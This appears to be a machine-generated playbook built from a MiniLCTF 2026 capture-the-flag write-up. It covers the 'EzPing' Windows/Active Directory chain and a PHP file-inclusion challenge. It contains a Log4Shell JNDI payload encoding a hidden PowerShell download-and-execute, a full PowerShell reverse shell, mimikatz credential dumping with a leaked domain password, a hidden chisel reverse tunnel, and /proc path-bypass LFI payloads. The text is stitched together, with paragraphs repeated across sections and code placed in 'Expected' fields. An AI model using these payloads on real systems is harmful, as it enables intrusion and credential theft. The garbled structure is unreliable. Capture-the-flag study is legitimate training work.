# EzPing

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-22A6BBB8A7874845`
> Repository: XDSEC/miniLCTF_2026
> Original path: Writeups/Starfall Koi/copperkoi.md
> Source: https://github.com/XDSEC/miniLCTF_2026/blob/9982ed2b9bae0d1808f1735c46ec65df9c0409a6/Writeups/Starfall%20Koi/copperkoi.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** MiniLCTF 2026
**Difficulty:** 

## Description

https://copperkoi.cn/post/p_e7e55a5fbc52

## Concept

https://copperkoi.cn/post/p_e7e55a5fbc52

## Objective

Reproduce the documented solution for EzPing and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- flag01
- flag01 (command 2)
- 进域
- 进域 (command 2)

## Tools

nmap, burpsuite, netcat, python, file, impacket, bloodhound

## Phases

### flag_recovery: flag01

nmap 扫端口转了一圈没发现怎么进，，，后来没招了发现 25565 有个 minecraft 1.12.2 是利用点. CVE-2021-44228 log4shell 利用 JNDIExploit-1.2-SNAPSHOT.jar jndi reverse shell. JNDIExploit-1.2-SNAPSHOT.jar 起服务. {target_ip}:8000/s 起 python server 准备 reverse shell 脚本，9001 nc 监听. 进服发 payload. 实际上是 powershell -w h -c "iex(iwr http://{target_ip}:8000/s)". getshell. whoami /priv 有 SeImpersonatePrivilege 且有 Print Spooler，直接 PrintSpoofer 提权拿下 system. flag01 就在桌面，其实不提权也能拿.

```bash
java -jar JNDIExploit-1.2-SNAPSHOT.jar -i {target_ip} -l 1389 -p 8888
```

**Expected:** $c=New-Object Net.Sockets.TCPClient('{target_ip}',9001)
$s=$c.GetStream()
[byte[]]$b=0..65535|%{0}
while(($i=$s.Read($b,0,$b.Length)) -ne 0){
  $d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i)
  $r=(iex $d 2>&1 | Out-String)
  $p='PS '+(pwd).Path+'> '
  $o=([Text.Encoding]::ASCII).GetBytes($r+$p)
  $s.Write($o,0,$o.Length)
}
$c.Close()

### flag_recovery: flag01 (command 2)

nmap 扫端口转了一圈没发现怎么进，，，后来没招了发现 25565 有个 minecraft 1.12.2 是利用点. CVE-2021-44228 log4shell 利用 JNDIExploit-1.2-SNAPSHOT.jar jndi reverse shell. JNDIExploit-1.2-SNAPSHOT.jar 起服务. {target_ip}:8000/s 起 python server 准备 reverse shell 脚本，9001 nc 监听. 进服发 payload. 实际上是 powershell -w h -c "iex(iwr http://{target_ip}:8000/s)". getshell. whoami /priv 有 SeImpersonatePrivilege 且有 Print Spooler，直接 PrintSpoofer 提权拿下 system. flag01 就在桌面，其实不提权也能拿.

Documented artifact:
${jndi:ldap://{target_ip}:1389/Basic/Command/Base64/cG93ZXJzaGVsbCAtdyBoIC1jICJpZXgoaXdyIGh0dHA6Ly8xOTIuMTY4LjE2Mi4xOjgwMDAvcyki}

**Expected:** $c=New-Object Net.Sockets.TCPClient('{target_ip}',9001)
$s=$c.GetStream()
[byte[]]$b=0..65535|%{0}
while(($i=$s.Read($b,0,$b.Length)) -ne 0){
  $d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i)
  $r=(iex $d 2>&1 | Out-String)
  $p='PS '+(pwd).Path+'> '
  $o=([Text.Encoding]::ASCII).GetBytes($r+$p)
  $s.Write($o,0,$o.Length)
}
$c.Close()

### analysis: 进域

mimikatz 读 lsa secrets. 也是呃直接拿下 MINIL\sql_backup : 7cd4A7b@3F2dE0eb. 反向 socks 进内网，我们的这个呃 Windows 环境也是十分的差劲，索性代理到 kali 好了. Windows 起 chisel server. web01 chisel client 连 wsl 写了一个配置方便 proxychains4 连. nltest /dsgetdc:minil.ctf 得到 dc {target_ip}.

```bash
chisel server --reverse -p 8001
```

### analysis: 进域 (command 2)

mimikatz 读 lsa secrets. 也是呃直接拿下 MINIL\sql_backup : 7cd4A7b@3F2dE0eb. 反向 socks 进内网，我们的这个呃 Windows 环境也是十分的差劲，索性代理到 kali 好了. Windows 起 chisel server. web01 chisel client 连 wsl 写了一个配置方便 proxychains4 连. nltest /dsgetdc:minil.ctf 得到 dc {target_ip}.

```bash
Start-Process C:\Users\Public\chisel.exe -ArgumentList 'client {target_ip}:8001 R:0.0.0.0:1080:socks' -WindowStyle Hidden
```

### analysis: 进域 (command 3)

mimikatz 读 lsa secrets. 也是呃直接拿下 MINIL\sql_backup : 7cd4A7b@3F2dE0eb. 反向 socks 进内网，我们的这个呃 Windows 环境也是十分的差劲，索性代理到 kali 好了. Windows 起 chisel server. web01 chisel client 连 wsl 写了一个配置方便 proxychains4 连. nltest /dsgetdc:minil.ctf 得到 dc {target_ip}.

```bash
printf 'strict_chain\nproxy_dns\n[ProxyList]\nsocks5 {target_ip} 1080\n' > /tmp/pc.conf
```

### analysis: intro

miniL 2026 Hdphp

```php
<?php
if (isset($_GET['f']) && !preg_match('/flag|file|php|data|zip|phar|(proc|dev|bin|usr|var).{15,}/i', $_GET['f'])) {
    usleep(200000);
    include $_GET['f'];
} else {
    highlight_file(__FILE__);
}
```

### analysis: revisit

那么回到我们最初的题目. HackTricks 有一个比较简洁的方法论，枚举工作进程 pid -> 强制 nginx 创建临时文件 -> 将 fd 映射到文件 -> 包含执行. 我们可以利用 %0a 换行绕过正则实现 /proc 长路径. 下面这种 include 路径可以把 deleted fd 当文件 include. 前面的 /proc/self/fd/\n/../../../ 是诱饵，是让 lstat() 失败防止直接 readlink，最后由内核按 procfd reopen. 我们最耿直的 payload /proc//fd/ 直接 readlink 会走到已删掉的旧 pathname，但它已经 unlink 了所以根本读不到. 这里有一个优化的更简洁的 payload，原理是一样的. 只不过下面的 copperkoi 是不存在的，利用了 tsrm_realpath_r() 的 trick. 虽然这个 payload 没有用到 %0a，但我们可以利用 %0a 读长路径，通过 /proc/self/fd/0%0a/../../../1/task/1/children 读到 其

```bash
/proc/self/fd/%0a/../../..//fd/
```

**Expected:** 8 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26

### analysis: revisit (command 2)

那么回到我们最初的题目. HackTricks 有一个比较简洁的方法论，枚举工作进程 pid -> 强制 nginx 创建临时文件 -> 将 fd 映射到文件 -> 包含执行. 我们可以利用 %0a 换行绕过正则实现 /proc 长路径. 下面这种 include 路径可以把 deleted fd 当文件 include. 前面的 /proc/self/fd/\n/../../../ 是诱饵，是让 lstat() 失败防止直接 readlink，最后由内核按 procfd reopen. 我们最耿直的 payload /proc//fd/ 直接 readlink 会走到已删掉的旧 pathname，但它已经 unlink 了所以根本读不到. 这里有一个优化的更简洁的 payload，原理是一样的. 只不过下面的 copperkoi 是不存在的，利用了 tsrm_realpath_r() 的 trick. 虽然这个 payload 没有用到 %0a，但我们可以利用 %0a 读长路径，通过 /proc/self/fd/0%0a/../../../1/task/1/children 读到 其

Documented artifact:
include/file_get_contents
-> _php_stream_fopen()
-> expand_filepath()
-> expand_filepath_with_mode(..., CWD_FILEPATH)
-> virtual_file_ex()
-> tsrm_realpath_r()
-> open(realpath)

**Expected:** 8 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26

### analysis: revisit (command 3)

那么回到我们最初的题目. HackTricks 有一个比较简洁的方法论，枚举工作进程 pid -> 强制 nginx 创建临时文件 -> 将 fd 映射到文件 -> 包含执行. 我们可以利用 %0a 换行绕过正则实现 /proc 长路径. 下面这种 include 路径可以把 deleted fd 当文件 include. 前面的 /proc/self/fd/\n/../../../ 是诱饵，是让 lstat() 失败防止直接 readlink，最后由内核按 procfd reopen. 我们最耿直的 payload /proc//fd/ 直接 readlink 会走到已删掉的旧 pathname，但它已经 unlink 了所以根本读不到. 这里有一个优化的更简洁的 payload，原理是一样的. 只不过下面的 copperkoi 是不存在的，利用了 tsrm_realpath_r() 的 trick. 虽然这个 payload 没有用到 %0a，但我们可以利用 %0a 读长路径，通过 /proc/self/fd/0%0a/../../../1/task/1/children 读到 其

```bash
/proc//fd/copperkoi/../
```

**Expected:** 8 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26

## Source

- Repository: `XDSEC/miniLCTF_2026`
- Path: `Writeups/Starfall Koi/copperkoi.md`
- Commit: `9982ed2b9bae0d1808f1735c46ec65df9c0409a6`
- URL: https://github.com/XDSEC/miniLCTF_2026/blob/9982ed2b9bae0d1808f1735c46ec65df9c0409a6/Writeups/Starfall%20Koi/copperkoi.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
